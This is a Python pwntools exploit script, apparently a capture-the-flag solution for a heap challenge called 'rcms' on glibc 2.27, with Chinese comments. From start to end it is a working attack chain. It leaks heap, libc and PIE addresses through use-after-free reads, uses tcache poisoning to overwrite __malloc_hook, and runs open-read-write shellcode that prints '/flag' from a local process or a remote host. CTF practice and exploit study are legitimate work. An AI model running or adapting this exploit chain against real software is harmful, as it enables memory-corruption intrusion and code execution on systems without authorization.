#!/usr/bin/env python3
# rcms 2.27 tcache poisoning 版（本地/远程通用，本地用 ld-2.27）
from pwn import *

context.arch = 'amd64'
context.log_level = 'info'

# 2.27 偏移
MALLOC_HOOK = 0x3ebc30
UNSORTED_LEAK = 0x3ebca0   # main_arena + 0x60 (2.27)
GIFT_OFF = 0xfd8
HEAP_OFF = 0x2a0           # chunk0_data - heap_base

def start(remote_mode=False):
    if remote_mode:
        return remote('192.168.110.1', 1337)
    return process(['./ld-2.27.so', './pwn'], env={'LD_LIBRARY_PATH': './libc227_dir'})

def menu(i):
    p.sendlineafter(b'5.exit', str(i).encode())
def add(idx, size, data):
    menu(1)
    p.sendlineafter(b'which one do u want to connect:', str(idx).encode())
    p.sendlineafter(b'how much time do u want:', str(size).encode())
    p.sendafter(b'plz input cmd:', data)
def free(idx):
    menu(2)
    p.sendlineafter(b'which connection do u want to delet:', str(idx).encode())
def change(idx, data):
    menu(3)
    p.sendlineafter(b'which connection do u want to change:', str(idx).encode())
    p.sendafter(b'plz input ur cmd:', data)
def show(idx):
    menu(4)
    p.sendlineafter(b'which connection do u want to show:', str(idx).encode())
    data = p.recvuntil(b'show connection', drop=True)  # "\n" + leaked + "\n"
    return data[1:-1]   # 6 字节地址

import sys
remote_mode = len(sys.argv) > 1 and sys.argv[1] == 'remote'
p = start(remote_mode)

# 1. leak heap
add(0, 0x60, b'C'*0x60); add(1, 0x60, b'D'*0x60)
free(0); free(1)
h = u64(show(1).ljust(8, b'\x00'))
heap_base = h - HEAP_OFF
log.info('heap_base = %#x', heap_base)

# 2. leak libc
add(2, 0x430, b'A'*0x430); add(3, 0x430, b'B'*0x430)
free(2)
l = u64(show(2).ljust(8, b'\x00'))
libc_base = l - UNSORTED_LEAK
log.info('libc_base = %#x', libc_base)

# 3. leak PIE via tcache poisoning to gift user data (heap_base+0x10)
add(4, 0x20, b'E'*0x20)
free(4)
change(4, p64(heap_base + 0x10))
add(5, 0x20, b'F'*0x20)
add(6, 0x20, b'\x41')       # malloc 返回 heap_base+0x10, 污染 gift 指针低字节
gift = u64((b'\xd8' + show(6)[1:]).ljust(8, b'\x00'))
pie_base = gift - GIFT_OFF
log.info('gift = %#x  pie_base = %#x', gift, pie_base)

# 4. tcache poisoning -> __malloc_hook = gift
malloc_hook = libc_base + MALLOC_HOOK
add(7, 0x60, b'G'*0x60)
free(7)
change(7, p64(malloc_hook))
add(8, 0x60, b'H'*0x60)
add(9, 0x60, p64(gift))

# 5. trigger malloc -> gift -> ORW shellcode
sc = asm('''
    xor rsi, rsi
    xor rdx, rdx
    mov rax, 0x67616c662f
    push rax
    mov rdi, rsp
    mov rax, 2
    syscall
    mov rdi, rax
    mov rsi, rsp
    mov rdx, 0x100
    xor rax, rax
    syscall
    mov rdx, rax
    mov rdi, 1
    mov rax, 1
    syscall
    mov rax, 60
    syscall
''')
menu(1)
p.sendlineafter(b'which one do u want to connect:', b'10')
p.sendlineafter(b'how much time do u want:', b'96')
p.recvuntil(b'what are u want say to me?')
p.send(sc)
out = p.recvall(timeout=5)
print(out)
p.close()
